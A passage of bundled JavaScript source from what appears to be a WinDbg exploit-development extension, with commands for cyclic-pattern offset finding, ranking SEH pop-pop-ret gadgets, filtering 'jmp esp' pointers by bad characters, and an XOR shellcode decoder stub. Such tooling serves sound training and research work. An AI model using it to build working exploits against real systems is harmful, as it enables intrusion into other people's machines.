    version: "Show loaded build identity"
  };
  function shortSummary(name, description, supplied) {
    var _a, _b, _c;
    return (_c = (_b = (_a = LISTING_SUMMARIES[name]) != null ? _a : supplied) != null ? _b : description.split(new RegExp("(?<=[.!?])\\s"))[0]) != null ? _c : description;
  }
  var toDocument = (entry) => __spreadProps(__spreadValues({}, entry), { summary: shortSummary(entry.name, entry.description, entry.summary) });
  function registryDocument(command2) {
    return { name: command2.name, description: command2.description, summary: shortSummary(command2.name, command2.description), usage: command2.usage, examples: command2.examples, category: categoryForName(command2.name) };
  }
  function groupedDocuments(registry2) {
    var _a, _b;
    const documents2 = /* @__PURE__ */ new Map();
    for (const command2 of registry2.getAll()) documents2.set(command2.name, registryDocument(command2));
    for (const entry of NAMESPACE_HELP_ENTRIES) documents2.set(entry.name, toDocument(entry));
    documents2.delete("rop");
    const groups = /* @__PURE__ */ new Map();
    for (const entry of [...documents2.values()].sort((a, b) => a.name.localeCompare(b.name))) {
      const category = (_a = entry.category) != null ? _a : categoryForName(entry.name);
      groups.set(category, [...(_b = groups.get(category)) != null ? _b : [], entry]);
    }
    return groups;
  }
  var OVERVIEW_WORKFLOW = [
    ["crash", ["triage", "findmsp", "stackmap", "landing"]],
    ["target", ["modules", "memory", "code_caves"]],
    ["payload", ["pattern_create", "pattern_offset", "badchars"]],
    ["rop", ["rop.scan_live", "rop.query", "rop.capabilities", "rop.gadget_info", "rop.equiv", "rop.plan", "rop.generate", "rop.build", "rop.chain_edit", "rop.memory_plan", "rop.verify", "rop.prove"]],
    ["pe-api", ["sc.iat", "sc.iat_scan", "sc.iat_find", "sc.resolve"]],
    ["shellcode", ["encode", "egghunter"]],
    ["seh", ["seh", "seh_ppr"]],
    ["strings", ["str.find"]],
    ["format", ["fmt_build"]]
  ];
  function overviewGroups(all) {
    const index = new Map(all.map((entry) => [entry.name, entry]));
    const groups = /* @__PURE__ */ new Map();
    for (const [category, names] of OVERVIEW_WORKFLOW) {
      const entries = names.map((name) => index.get(name)).filter((entry) => !!entry);
      if (entries.length > 0) groups.set(category, entries);
    }
    return groups;
  }
  function documents(registry2) {
    return [...groupedDocuments(registry2).values()].flat().sort((a, b) => a.name.localeCompare(b.name));
  }
  function namespaceTask(name, entry) {
    if (name === "rop") {
      if (["rop.scan", "rop.scan_live", "rop.query", "rop.capabilities", "rop.pivots", "rop.find", "rop_find"].includes(entry.name)) return "discovery";
      if (["rop.plan", "rop.emit", "rop.synthesize"].includes(entry.name)) return "planning";
      if (["rop.verify", "rop.prove"].includes(entry.name)) return "validation";
      if (entry.name.startsWith("rop.corpus.")) return "persistence";
      if (["rop.export", "rop.build"].includes(entry.name)) return "export";
      if (["rop.gadget_info", "rop.equiv"].includes(entry.name)) return "analysis";
      if (["rop.chain_edit", "rop.memory_plan"].includes(entry.name)) return "editing";
      if (["retn", "add_esp"].includes(entry.name)) return "control flow";
      return "construction";
    }
    if (name === "sc") {
      if (entry.name.startsWith("sc.iat")) return "imports";
      if (["sc.exports", "sc.export", "sc.exportat", "sc.exportdir", "sc.exportwalk", "sc.resolve", "sc.hash", "sc.hashes", "sc.hashresolve", "sc.algorithms"].includes(entry.name)) return "api resolution";
      return "pe and modules";
    }
    return "commands";
  }
  function namespaceDocuments(name, all) {
    var _a;
    const normalized = name.toLowerCase();
    const matches = all.filter((entry) => {
      var _a2, _b, _c;
      if (normalized === "rop") return ((_a2 = entry.category) != null ? _a2 : categoryForName(entry.name)) === "rop";
      if (normalized === "seh") return ((_b = entry.category) != null ? _b : categoryForName(entry.name)) === "seh";
      if (["crash", "payload", "target", "shellcode", "pe-api", "strings", "format", "tools"].includes(normalized)) {
        return ((_c = entry.category) != null ? _c : categoryForName(entry.name)) === normalized;
      }
      return entry.name.startsWith(`${normalized}.`);
    });
    if (matches.length === 0) return void 0;
    const groups = /* @__PURE__ */ new Map();
    for (const entry of matches) {
      const task = namespaceTask(normalized, entry);
      groups.set(task, [...(_a = groups.get(task)) != null ? _a : [], entry]);
    }
    return groups;
  }
  function searchDocuments(query, all) {
    const needle = query.toLowerCase();
    return all.filter((entry) => {
      var _a;
      return [entry.name, entry.summary, entry.description, ...(_a = entry.keywords) != null ? _a : []].filter((value) => Boolean(value)).some((value) => value.toLowerCase().includes(needle));
    }).sort((a, b) => {
      const score = (entry) => entry.name.toLowerCase().includes(needle) ? 0 : 1;
      return score(a) - score(b) || a.name.localeCompare(b.name);
    });
  }
  function groupByCategory(entries) {
    var _a, _b;
    const groups = /* @__PURE__ */ new Map();
    for (const entry of entries) {
      const category = (_a = entry.category) != null ? _a : categoryForName(entry.name);
      groups.set(category, [...(_b = groups.get(category)) != null ? _b : [], entry]);
    }
    return groups;
  }
  function print2(lines) {
    for (const line of lines) print(line);
  }
  function createHelpCommand(registry2) {
    return {
      name: "help",
      description: "List commands or show detailed command help.",
      usage: "dx @$osed().help(command?, mode?)",
      examples: ["dx @$osed().help()", 'dx @$osed().help("workflow")', 'dx @$osed().help("all")', 'dx @$osed().help("sc.iat", "full")'],
      schema: { command: { type: "string" }, mode: { type: "string" } },
      execute(options) {
        const commandName = options.command;
        const mode = options.mode;
        if (!commandName) {
          const groups = overviewGroups(documents(registry2));
          print2(renderOverview(groups));
          return { command: "help", args: options, success: true, findings: [...groups.values()].flat(), warnings: [], errors: [], schema: { command: { type: "string", optional: true }, mode: { type: "string", optional: true } } };
        }
        if (commandName.toLowerCase() === "all") {
          const groups = groupedDocuments(registry2);
          print2(renderAll(groups));
          return { command: "help", args: options, success: true, findings: [...groups.values()].flat(), warnings: [], errors: [] };
        }
        if (commandName.toLowerCase() === "workflow" || commandName.toLowerCase() === "guide") {
          print2(renderWorkflow());
          return { command: "help", args: options, success: true, findings: [{ workflow: true }], warnings: [], errors: [] };
        }
        if (mode && mode.toLowerCase() !== "full") return { command: "help", args: options, success: false, findings: [], warnings: [], errors: [`Unknown help mode '${mode}'. Use 'full'.`] };
        const all = documents(registry2);
        if (commandName.startsWith("?")) {
          const query = commandName.slice(1).trim();
          if (!query) return { command: "help", args: options, success: false, findings: [], warnings: [], errors: ["Search query cannot be empty."] };
          const matches = searchDocuments(query, all);
          print2(renderSearch(query, groupByCategory(matches), matches.length));
          return { command: "help", args: options, success: true, findings: matches, warnings: [], errors: [] };
        }
        const namespace = namespaceDocuments(commandName, all);
        if (namespace) {
          print2(renderNamespace(commandName, namespace));
          return { command: "help", args: options, success: true, findings: [...namespace.values()].flat(), warnings: [], errors: [] };
        }
        const command2 = registry2.get(commandName);
        const helper = findHelpEntry(commandName === "rop" ? "rop.find" : commandName);
        if (!command2 && !helper) {
          const suffix = commandName.toLowerCase();
          const matches = all.filter((entry) => entry.name.toLowerCase().endsWith(`.${suffix}`));
          if (matches.length === 1) {
            const resolved = matches[0];
            const resolvedHelper = findHelpEntry(resolved.name);
            const resolvedCommand = registry2.get(resolved.name);
            print2((mode == null ? void 0 : mode.toLowerCase()) === "full" ? renderFullDetail(resolved) : renderCompactDetail(resolved));
            return resolvedHelper ? { command: "help", args: options, success: true, findings: helpRows(resolvedHelper), warnings: [], errors: [] } : { command: "help", args: options, success: true, findings: [{ name: resolvedCommand.name, description: resolvedCommand.description, usage: resolvedCommand.usage, examples: resolvedCommand.examples, schema: resolvedCommand.schema }], warnings: [], errors: [], schema: resolvedCommand.schema };
          }
          if (matches.length > 1) {
            print2(renderCandidates(commandName, matches));
            return { command: "help", args: options, success: false, findings: matches, warnings: [], errors: [`'${commandName}' matches multiple commands.`] };
          }
          return { command: "help", args: options, success: false, findings: [], warnings: [], errors: [`Unknown command '${commandName}'.`] };
        }
        const document = helper ? toDocument(helper) : registryDocument(command2);
        print2((mode == null ? void 0 : mode.toLowerCase()) === "full" ? renderFullDetail(document) : renderCompactDetail(document));
        if (helper) return { command: "help", args: options, success: true, findings: helpRows(helper), warnings: [], errors: [] };
        return { command: "help", args: options, success: true, findings: [{ name: command2.name, description: command2.description, usage: command2.usage, examples: command2.examples, schema: command2.schema }], warnings: [], errors: [], schema: command2.schema };
      }
    };
  }

  // src/commands/reload.ts
  function createReloadCommand(registry2) {
    return {
      name: "reload",
      description: "Clear and re-register command registry.",
      usage: "dx @$osed().reload()",
      examples: ["dx @$osed().reload()"],
      schema: {},
      execute(options) {
        var _a, _b;
        const result3 = registry2.reload();
        result3.args = options;
        section("Reload");
        if (result3.success) {
          info(`Re-registered ${(_b = (_a = result3.findings[0]) == null ? void 0 : _a.commandCount) != null ? _b : 0} commands.`);
        } else {
          for (const err of result3.errors) {
            error(err);
          }
        }
        whyItMatters("Fast in-session reload shortens debug-iterate-test cycles.");
        return result3;
      }
    };
  }

  // src/commands/seh_ppr.ts
  function addressBytes(address, pointerSize) {
    const bytes = [];
    for (let i = 0; i < pointerSize; i += 1) {
      bytes.push(Number(address >> BigInt(i * 8) & BigInt(255)));
    }
    return bytes;
  }
  function isBadcharSafe(address, pointerSize, exclude) {
    if (exclude.length === 0) {
      return true;
    }
    const blocked2 = new Set(exclude);
    return !addressBytes(address, pointerSize).some((value) => blocked2.has(value));
  }
  function scoreFinding(badcharSafe, aslr, safeseh) {
    let score = 0;
    const reasons = [];
    if (badcharSafe) {
      score += 35;
      reasons.push("address bytes avoid excluded badchars");
    } else {
      score -= 40;
      reasons.push("address bytes contain excluded badchars");
    }
    if (aslr === "disabled") {
      score += 25;
      reasons.push("module has ASLR disabled");
    } else if (aslr === "unknown") {
      score += 5;
      reasons.push("module ASLR state unknown");
    } else {
      score -= 20;
      reasons.push("module has ASLR enabled");
    }
    if (safeseh === "disabled") {
      score += 30;
      reasons.push("module SafeSEH is disabled");
    } else if (safeseh === "unknown") {
      score += 10;
      reasons.push("module SafeSEH state unknown");
    } else {
      score -= 40;
      reasons.push("module SafeSEH is enabled");
    }
    return { score, reasons };
  }
  function normalizeMode(value) {
    return value === "thorough" ? "thorough" : "fast";
  }
  function createSehPprCommand() {
    return {
      name: "seh_ppr",
      description: "Find and rank pop-pop-ret candidates for SEH workflows.",
      usage: "dx @$osed().seh_ppr('libspp.dll', '00 0A 0D', 50, true, 'fast')",
      examples: ["dx @$osed().seh_ppr()", "dx @$osed().seh_ppr('libspp.dll', '00 0A 0D', 100, true, 'thorough')"],
      schema: {
        module: { type: "string" },
        exclude: { type: "array", elementType: "number", default: [] },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        executableOnly: { type: "boolean", default: true },
        mode: { type: "string", enum: ["fast", "thorough"], default: "fast" }
      },
      execute(options) {
        var _a, _b, _c, _d, _e, _f, _g;
        const pointerSize = getPointerSize();
        const normalizedExclude = normalizeByteArray((_a = options.exclude) != null ? _a : []);
        const executableOnly = (_b = options.executableOnly) != null ? _b : true;
        const maxResults = Math.min((_c = options.maxResults) != null ? _c : 50, 200);
        const mode = normalizeMode(options.mode);
        const moduleFilter = options.module;
        const warnings = [];
        if (normalizedExclude.warning) {
          warnings.push(normalizedExclude.warning);
        }
        const findings = [];
        const seen = /* @__PURE__ */ new Set();
        const patterns = knownPatterns().filter((p) => /^pop \w+ ; pop \w+ ; ret$/.test(p.mnemonic)).map((p) => p.bytes);
        for (const pattern of patterns) {
          if (findings.length >= maxResults) {
            break;
          }
          const remaining = Math.max(1, maxResults - findings.length);
          const scan = scanPattern(
            {
              module: moduleFilter,
              executableOnly,
              maxResults: remaining,
              chunkSize: mode === "thorough" ? 4096 : 16384
            },
            Uint8Array.from(pattern)
          );
          warnings.push(...scan.warnings.map((warning) => `${warning.region}: ${warning.message}`));
          for (const hit of scan.hits) {
            const key2 = hit.toString();
            if (seen.has(key2)) {
              continue;
            }
            seen.add(key2);
            const candidate = tryReadMemory(hit, 3);
            if (!candidate) {
              continue;
            }
            const validated = validateInstructionCandidate(candidate, true, true);
            if (!validated.flags.decoded || !validated.flags.mnemonicMatch || !validated.flags.executable) {
              continue;
            }
            const moduleInfo = findModuleByAddress(hit);
            const moduleName = (_d = moduleInfo == null ? void 0 : moduleInfo.name) != null ? _d : "<outside module>";
            const moduleOffset2 = moduleInfo ? `0x${(hit - moduleInfo.base).toString(16).toUpperCase()}` : "n/a";
            const aslr = (_e = moduleInfo == null ? void 0 : moduleInfo.aslr) != null ? _e : "unknown";
            const safeseh = (_f = moduleInfo == null ? void 0 : moduleInfo.safeseh) != null ? _f : "unknown";
            const badcharSafe = isBadcharSafe(hit, pointerSize, normalizedExclude.values);
            const scored = scoreFinding(badcharSafe, aslr, safeseh);
            findings.push({
              address: hit,
              module: moduleName,
              module_offset: moduleOffset2,
              instructions: (_g = validated.mnemonic) != null ? _g : "pop ? ; pop ? ; ret",
              badchar_safe: badcharSafe,
              aslr,
              safeseh,
              score: scored.score,
              reasons: scored.reasons
            });
            if (findings.length >= maxResults) {
              break;
            }
          }
        }
        findings.sort((a, b) => {
          if (a.score !== b.score) {
            return b.score - a.score;
          }
          return a.address < b.address ? -1 : 1;
        });
        section("SEH PPR Candidates");
        table(
          [
            { key: "rank", header: "Rank", width: 6 },
            { key: "address", header: "Address", width: 18 },
            { key: "module", header: "Module", width: 18 },
            { key: "offset", header: "Offset", width: 12 },
            { key: "instr", header: "Instructions", width: 24 },
            { key: "badchar", header: "BadChar", width: 8 },
            { key: "aslr", header: "ASLR", width: 8 },
            { key: "safeseh", header: "SafeSEH", width: 8 },
            { key: "score", header: "Score", width: 6 }
          ],
          findings.map((finding, index) => ({
            rank: `${index + 1}`,
            address: formatAddress(finding.address, pointerSize),
            module: finding.module,
            offset: finding.module_offset,
            instr: finding.instructions,
            badchar: finding.badchar_safe ? "safe" : "bad",
            aslr: finding.aslr,
            safeseh: finding.safeseh,
            score: `${finding.score}`
          }))
        );
        whyItMatters("Reliable pop-pop-ret selection is central to practical SEH overwrite exploitation.");
        return {
          command: "seh_ppr",
          args: __spreadProps(__spreadValues({}, options), {
            exclude: normalizedExclude.values,
            executableOnly,
            maxResults,
            mode
          }),
          success: true,
          findings,
          warnings,
          errors: []
        };
      }
    };
  }

  // src/commands/exploit.ts
  function result2(args, commands) {
    return {
      command: "exploit",
      args,
      success: true,
      findings: [{ commands }],
      warnings: [],
      errors: []
    };
  }
  function createExploitCommand() {
    return {
      name: "exploit",
      description: "Emit deterministic exploit-development command workflows.",
      usage: "dx @$osed().exploit(mode, tag?, offset?, address?)",
      examples: [
        'dx @$osed().exploit("egghunter", "W00T", 260)',
        'dx @$osed().exploit("offset")',
        'dx @$osed().exploit("badchars", "", 0, 0x00B8F900)'
      ],
      schema: {
        mode: { type: "string", enum: ["egghunter", "offset", "badchars"], required: true },
        tag: { type: "string" },
        offset: { type: "number" },
        address: { type: "number" }
      },
      execute(options) {
        const mode = options.mode;
        const tag = options.tag || "W00T";
        const offset = options.offset;
        const address = options.address;
        let commands = [];
        if (mode === "egghunter") {
          commands = [
            `dx @$osed().egghunter("${tag}")`
          ];
        } else if (mode === "offset") {
          commands = ["dx @$osed().pattern_create(300)", "dx @$osed().pattern_offset(<value>)"];
        } else if (mode === "badchars") {
          if (address === void 0) {
            throw new Error("exploit.badchars requires address.");
          }
          commands = [`dx @$osed().badchars(${address})`];
        } else {
          throw new Error(`Unsupported exploit mode: ${String(mode)}`);
        }
        for (const command2 of commands) {
          print(command2);
        }
        return result2(options, commands);
      }
    };
  }

  // src/logic/pattern_scan_logic.ts
  var CYCLIC_MAX_LENGTH = 62 * 62 * 62;
  function buildHaystacks(length) {
    const requested = Number.isFinite(length) ? Math.trunc(length) : 0;
    return {
      msf: generateMsfPattern(Math.max(4, Math.min(requested, MSF_MAX_LENGTH))),
      cyclic: generateCyclicPattern(Math.max(4, Math.min(Math.max(requested, 2e4), CYCLIC_MAX_LENGTH)))
    };
  }
  function confidenceFor(haystack, needle, firstOffset) {
    return haystack.indexOf(needle, firstOffset + 1) === -1 ? "EXACT" : "CONSERVATIVE";
  }
  function matchRegisterValue(low322, haystacks) {
    const needle = decodeOffsetNeedle(low322 >>> 0);
    for (const kind of ["msf", "cyclic"]) {
      const offset = haystacks[kind].indexOf(needle);
      if (offset >= 0) {
        return { kind, offset, confidence: confidenceFor(haystacks[kind], needle, offset) };
      }
    }
    return void 0;
  }
  function bufferToLatin1(buffer) {
    let text = "";
    for (let index = 0; index < buffer.length; index += 1) {
      text += String.fromCharCode(buffer[index]);
    }
    return text;
  }
  function locatePatternInBuffer(buffer, haystacks, maxProbe = 64) {
    const text = bufferToLatin1(buffer);
    const cap = Math.min(text.length, maxProbe);
    for (const kind of ["msf", "cyclic"]) {
      const haystack = haystacks[kind];
      for (let length = cap; length >= 4; length -= 1) {
        const needle = text.slice(0, length);
        const offset = haystack.indexOf(needle);
        if (offset >= 0) {
          return { kind, offset, length, confidence: confidenceFor(haystack, needle, offset) };
        }
      }
    }
    return void 0;
  }
  function dwordAt(buffer, index) {
    if (index < 0 || index + 4 > buffer.length) {
      return void 0;
    }
    return (buffer[index] | buffer[index + 1] << 8 | buffer[index + 2] << 16 | buffer[index + 3] << 24) >>> 0;
  }

  // src/commands/findmsp.ts
  var MIN_POINTER = BigInt(65536);
  var MAX_STACK_MATCHES = 100;
  function low32(value) {
    return Number(value & BigInt(4294967295)) >>> 0;
  }
  function scanRegisters(regs, haystacks, probeBytes) {
    const matches = [];
    for (const register2 of regs.all) {
      const direct = matchRegisterValue(low32(register2.value), haystacks);
      if (direct) {
        matches.push({
          source: register2.name.toLowerCase(),
          type: "register",
          kind: direct.kind,
          offset: direct.offset,
          confidence: direct.confidence,
          detail: "register overwritten with pattern bytes"
        });
        continue;
      }
      if (register2.value < MIN_POINTER) {
        continue;
      }
      const buffer = tryReadMemory(register2.value, probeBytes);
      if (!buffer) {
        continue;
      }
      const located = locatePatternInBuffer(buffer, haystacks);
      if (located) {
        matches.push({
          source: register2.name.toLowerCase(),
          type: "pointer",
          kind: located.kind,
          offset: located.offset,
          confidence: located.confidence,
          detail: `points into pattern (${located.length} contiguous bytes readable)`
        });
      }
    }
    return matches;
  }
  function scanStack(regs, haystacks, stackBytes) {
    var _a;
    if (regs.sp === void 0) {
      return { matches: [], truncated: false, readable: false };
    }
    const buffer = tryReadMemory(regs.sp, stackBytes);
    if (!buffer) {
      return { matches: [], truncated: false, readable: false };
    }
    const label = ((_a = regs.spName) != null ? _a : "sp").toLowerCase();
    const matches = [];
    let truncated = false;
    for (let index = 0; index + 4 <= buffer.length; index += 4) {
      const value = dwordAt(buffer, index);
      if (value === void 0) {
        continue;
      }
      const match = matchRegisterValue(value, haystacks);
      if (!match) {
        continue;
      }
      if (matches.length >= MAX_STACK_MATCHES) {
        truncated = true;
        break;
      }
      matches.push({
        source: `${label}+0x${index.toString(16)}`,
        type: "stack",
        kind: match.kind,
        offset: match.offset,
        confidence: match.confidence,
        detail: "stack slot holds pattern bytes"
      });
    }
    return { matches, truncated, readable: true };
  }
  function scanSeh(pointerSize, haystacks) {
    if (pointerSize !== 4) {
      return { matches: [] };
    }
    const teb = resolveTeb32Address(host.currentThread);
    if (!teb) {
      return { matches: [], warning: "TEB unavailable for SEH walk." };
    }
    try {
      const records = readSehRecords(teb, 3);
      const matches = [];
      records.forEach((record, index) => {
        const fields = [
          { name: "next", value: record.next },
          { name: "handler", value: record.handler }
        ];
        for (const field of fields) {
          const match = matchRegisterValue(low32(field.value), haystacks);
          if (match) {
            matches.push({
              source: `seh[${index}].${field.name}`,
              type: "seh",
              kind: match.kind,
              offset: match.offset,
              confidence: match.confidence,
              detail: "SEH record field holds pattern bytes"
            });
          }
        }
      });
      return { matches };
    } catch (error2) {
      const message = error2 instanceof Error ? error2.message : String(error2);
      return { matches: [], warning: `SEH read failed: ${message}` };
    }
  }
  function createFindMspCommand() {
    return {
      name: "findmsp",
      description: "Comprehensive cyclic-pattern offset scan across registers, the stack, SEH, and pointer targets.",
      usage: "dx @$osed().findmsp(patternLength?, stackBytes?, probeBytes?)",
      examples: ["dx @$osed().findmsp()", "dx @$osed().findmsp(20000, 4096)"],
      schema: {
        patternLength: { type: "number", min: 256, max: 1e5, default: 1e4 },
        stackBytes: { type: "number", min: 128, max: 8192, default: 2048 },
        probeBytes: { type: "number", min: 8, max: 256, default: 32 }
      },
      execute(options) {
        var _a;
        const pointerSize = getPointerSize();
        const patternLength = options.patternLength;
        const stackBytes = options.stackBytes;
        const probeBytes = options.probeBytes;
        const haystacks = buildHaystacks(patternLength);
        const regs = readRegisters(pointerSize);
        const registerMatches = scanRegisters(regs, haystacks, probeBytes);
        const stack = scanStack(regs, haystacks, stackBytes);
        const seh = scanSeh(pointerSize, haystacks);
        const matches = [...registerMatches, ...stack.matches, ...seh.matches];
        const ipName = ((_a = regs.ipName) != null ? _a : pointerSize === 8 ? "rip" : "eip").toLowerCase();
        const ipMatch = registerMatches.find((match) => match.source === ipName && match.type === "register");
        section("INSTRUCTION POINTER");
        if (ipMatch) {
          print(`${ipName.toUpperCase()} overwritten at pattern offset ${ipMatch.offset} (${ipMatch.kind}, ${ipMatch.confidence}).`);
        } else {
          print(`${ipName.toUpperCase()} does not hold cyclic-pattern bytes.`);
        }
        section("PATTERN MATCHES");
        if (matches.length === 0) {
          print("No cyclic-pattern evidence found in registers, stack, SEH, or pointer targets.");
        } else {
          table(
            [
              { key: "source", header: "Source", width: 16 },
              { key: "type", header: "Where", width: 10 },
              { key: "offset", header: "Offset", width: 8 },
              { key: "kind", header: "Pattern", width: 8 },
              { key: "confidence", header: "Conf", width: 12 },
              { key: "detail", header: "Detail" }
            ],
            matches.map((match) => ({
              source: match.source,
              type: match.type,
              offset: `${match.offset}`,
              kind: match.kind,
              confidence: match.confidence,
              detail: match.detail
            }))
          );
        }
        const warnings = [];
        if (!stack.readable) {
          warnings.push("Stack pointer memory was not readable; stack scan skipped.");
        } else if (stack.truncated) {
          warnings.push(`Stack scan stopped after ${MAX_STACK_MATCHES} matches; increase specificity or reduce stackBytes.`);
        }
        if (seh.warning) {
          warnings.push(seh.warning);
        }
        return {
          command: "findmsp",
          args: options,
          success: true,
          findings: [
            {
              pointerSize,
              instructionPointer: {
                register: ipName,
                value: regs.ip,
                matched: ipMatch !== void 0,
                offset: ipMatch == null ? void 0 : ipMatch.offset,
                pattern: ipMatch == null ? void 0 : ipMatch.kind,
                confidence: ipMatch == null ? void 0 : ipMatch.confidence
              },
              matches,
              counts: {
                register: registerMatches.filter((match) => match.type === "register").length,
                pointer: registerMatches.filter((match) => match.type === "pointer").length,
                stack: stack.matches.length,
                seh: seh.matches.length
              }
            }
          ],
          warnings,
          errors: []
        };
      }
    };
  }

  // src/logic/pointer_filter_logic.ts
  var REGISTER_CODE = {
    eax: 0,
    ecx: 1,
    edx: 2,
    ebx: 3,
    esp: 4,
    ebp: 5,
    esi: 6,
    edi: 7,
    rax: 0,
    rcx: 1,
    rdx: 2,
    rbx: 3,
    rsp: 4,
    rbp: 5,
    rsi: 6,
    rdi: 7
  };
  function encodeJumpToRegister(kind, register2) {
    const code = REGISTER_CODE[register2.trim().toLowerCase()];
    if (code === void 0) {
      return void 0;
    }
    switch (kind) {
      case "jmp":
        return [255, 224 + code];
      case "call":
        return [255, 208 + code];
      case "pushret":
        return [80 + code, 195];
      default:
        return void 0;
    }
  }
  function encodeInstructionSearch(text) {
    const parts = text.trim().toLowerCase().split(/\s+/);
    if (parts.length !== 2) {
      return void 0;
    }
    const [mnemonic, register2] = parts;
    if (mnemonic === "jmp" || mnemonic === "call") {
      return encodeJumpToRegister(mnemonic, register2);
    }
    if (mnemonic === "pushret" || mnemonic === "push+ret") {
      return encodeJumpToRegister("pushret", register2);
    }
    return void 0;
  }
  function addressToBytes(address, pointerSize) {
    const bytes = [];
    let value = address;
    for (let index = 0; index < pointerSize; index += 1) {
      bytes.push(Number(value & BigInt(255)));
      value >>= BigInt(8);
    }
    return bytes;
  }
  function addressHasBadchar(address, pointerSize, badchars) {
    if (badchars.length === 0) {
      return false;
    }
    const bad = new Set(badchars.map((value) => value & 255));
    return addressToBytes(address, pointerSize).some((byte) => bad.has(byte));
  }
  function badcharAddressFilter(badchars, pointerSize) {
    return {
      name: "badchar-free-address",
      predicate: (candidate) => !addressHasBadchar(candidate.address, pointerSize, badchars)
    };
  }
  function applyFilters(addresses, filters) {
    const kept = [];
    const rejected = [];
    for (const address of addresses) {
      const failing = filters.find((filter) => !filter.predicate({ address }));
      if (failing) {
        rejected.push({ address, failed: failing.name });
      } else {
        kept.push(address);
      }
    }
    return { kept, rejected };
  }

  // src/commands/find_ptr.ts
  function annotate(address, pointerSize) {
    const module = findModuleByAddress(address);
    if (!module) {
      return formatAddress(address, pointerSize);
    }
    return `${module.name}+0x${(address - module.base).toString(16).toUpperCase()}`;
  }
  function resolvePattern(options) {
    var _a;
    if (typeof options.instruction === "string" && options.instruction.trim().length > 0) {
      const encoded = encodeInstructionSearch(options.instruction);
      if (!encoded) {
        throw new Error(`Unrecognized instruction search '${options.instruction}'. Use e.g. 'jmp esp', 'call eax', 'pushret esp'.`);
      }
      return encoded;
    }
    const bytes = (_a = options.bytes) != null ? _a : [];
    if (bytes.length === 0 || bytes.some((value) => !Number.isInteger(value) || value < 0 || value > 255)) {
      throw new Error("Provide an 'instruction' (e.g. 'jmp esp') or a non-empty 'bytes' array of 0x00..0xFF integers.");
    }
    return bytes;
  }
  function createFindPtrCommand() {
    return {
      name: "find_ptr",
      description: "Search executable memory for an instruction or byte pattern and filter surviving pointers by bad characters.",
      usage: "dx @$osed().find_ptr(instruction, module?, badchars?, maxResults?, executableOnly?)",
      examples: [
        'dx @$osed().find_ptr("jmp esp")',
        'dx @$osed().find_ptr("call eax", "essfunc", "00 0A 0D")'
      ],
      schema: {
        instruction: { type: "string" },
        bytes: { type: "array", elementType: "number", default: [] },
        module: { type: "string" },
        executableOnly: { type: "boolean", default: true },
        badchars: { type: "array", elementType: "number", default: [] },
        maxResults: { type: "number", min: 1, max: 200, default: 20 }
      },
      execute(options) {
        var _a;
        const pointerSize = getPointerSize();
        const pattern = resolvePattern(options);
        const normalizedExclude = normalizeByteArray((_a = options.badchars) != null ? _a : []);
        const maxResults = options.maxResults;
        const executableOnly = options.executableOnly !== false;
        const scanCap = Math.min(Math.max(maxResults * 5, maxResults), 200);
        const scan = scanPattern(
          {
            module: options.module,
            executableOnly,
            maxResults: scanCap,
            chunkSize: 16384
          },
          Uint8Array.from(pattern)
        );
        const filters = [badcharAddressFilter(normalizedExclude.values, pointerSize)];
        const outcome = applyFilters(scan.hits, filters);
        const kept = outcome.kept.slice(0, maxResults);
        section("Pointer Search");
        info(`Pattern: ${pattern.map((byte) => byte.toString(16).toUpperCase().padStart(2, "0")).join(" ")}`);
        info(`Hits: ${scan.hits.length} scanned, ${outcome.rejected.length} rejected by bad chars, ${outcome.kept.length} surviving.`);
        if (kept.length === 0) {
          warn("No pointers survived the filter stack.");
        } else {
          table(
            [
              { key: "address", header: "Address", width: 18 },
              { key: "location", header: "Location", width: 24 },
              { key: "python", header: "Python", width: 14 }
            ],
            kept.map((hit) => ({
              address: formatAddress(hit, pointerSize),
              location: annotate(hit, pointerSize),
              python: `0x${hit.toString(16).toUpperCase()}`
            }))
          );
        }
        whyItMatters("Filtering pointers by bad characters up front prevents choosing an address the target will corrupt.");
        const warnings = scan.warnings.map((warning) => `${warning.region}: ${warning.message}`);
        if (normalizedExclude.warning) {
          warnings.push(normalizedExclude.warning);
        }
        return {
          command: "find_ptr",
          args: __spreadProps(__spreadValues({}, options), { badchars: normalizedExclude.values }),
          success: true,
          findings: [
            {
              pattern,
              badchars: normalizedExclude.values,
              filters: filters.map((filter) => filter.name),
              scanned: scan.hits.length,
              rejected: outcome.rejected.length,
              surviving: kept
            }
          ],
          warnings,
          errors: [],
          stats: scan.stats
        };
      }
    };
  }

  // src/commands/encode.ts
  var MAX_SHELLCODE_LEN = 65535;
  function buildXorStub(key2, payloadLen) {
    const k = key2 & 255;
    if (payloadLen <= 255) {
      return [
        235,
        14,
        // JMP SHORT to CALL (16)
        94,
        // POP ESI
        49,
        201,
        // XOR ECX, ECX
        177,
        payloadLen,
        // MOV CL, lo
        128,
        54,
        k,
        // XOR [ESI], key
        70,
        // INC ESI
        226,
        250,
        // LOOP xor_byte
        235,
        6,
        // JMP SHORT execute
        144,
        // NOP
        232,
        237,
        255,
        255,
        255
        // CALL decode_loop
      ];
    }
    const lo = payloadLen & 255;
    const hi = payloadLen >> 8 & 255;
    return [
      235,
      16,
      // JMP SHORT to CALL (18)
      94,
      // POP ESI
      49,
      201,
      // XOR ECX, ECX
      181,
      hi,
      // MOV CH, hi
      177,
      lo,
      // MOV CL, lo
      128,
      54,
      k,
      // XOR [ESI], key
      70,
      // INC ESI
      226,
      250,
      // LOOP xor_byte
      235,
      6,
      // JMP SHORT execute
      144,
      // NOP
      232,
      235,
      255,
      255,
      255
      // CALL decode_loop
    ];
  }
  function xorEncode(shellcode, key2) {
    return shellcode.map((b) => (b ^ key2) & 255);
  }
  function findXorKey(shellcode, exclude, hint) {
    const candidates2 = hint !== void 0 ? [hint & 255] : Array.from({ length: 255 }, (_, i) => i + 1);
    for (const key2 of candidates2) {
      if (key2 === 0 || exclude.has(key2)) continue;
      if (xorEncode(shellcode, key2).every((b) => !exclude.has(b))) return key2;
    }
    return void 0;
  }
  function parseShellcodeHex(raw) {
    if (Array.isArray(raw)) {
      return raw.map((b) => b & 255);
    }
    if (typeof raw !== "string" || !raw.trim()) {
      throw new Error("shellcode must be a non-empty hex string or byte array.");
    }
    const hex4 = raw.replace(/[^0-9a-fA-F]/g, "");
    if (hex4.length % 2 !== 0) {
      throw new Error("shellcode hex string must have an even number of hex digits.");
    }
    const result3 = [];
    for (let i = 0; i < hex4.length; i += 2) {
      result3.push(parseInt(hex4.slice(i, i + 2), 16));
    }
    return result3;
  }
  function toPython(bytes) {
    return `b"${bytes.map((b) => `\\x${b.toString(16).padStart(2, "0")}`).join("")}"`;
